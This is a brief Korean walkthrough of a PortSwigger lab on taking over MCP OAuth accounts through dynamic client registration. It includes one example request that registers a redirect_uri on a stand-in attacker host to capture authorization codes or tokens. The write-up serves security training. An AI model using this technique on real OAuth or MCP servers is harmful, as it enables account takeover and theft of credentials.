# 동적 클라이언트 등록을 통한 MCP OAuth 계정 탈취

- 원문: [Lab](https://portswigger.net/web-security/mcp/lab-mcp-oauth-account-takeover-via-dynamic-client-registration)
- 난이도: 🔴 고급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

동적 클라이언트 등록으로 MCP OAuth 계정 탈취.

## 풀이

동적 등록으로 `redirect_uri`를 공격자 주소로 지정해 인가 코드/토큰을 탈취.

```
POST /register  {"redirect_uris":["https://attacker/cb"]}
```

## 포인트

- 고급 랩. 동적 등록의 redirect_uri 검증 부재.
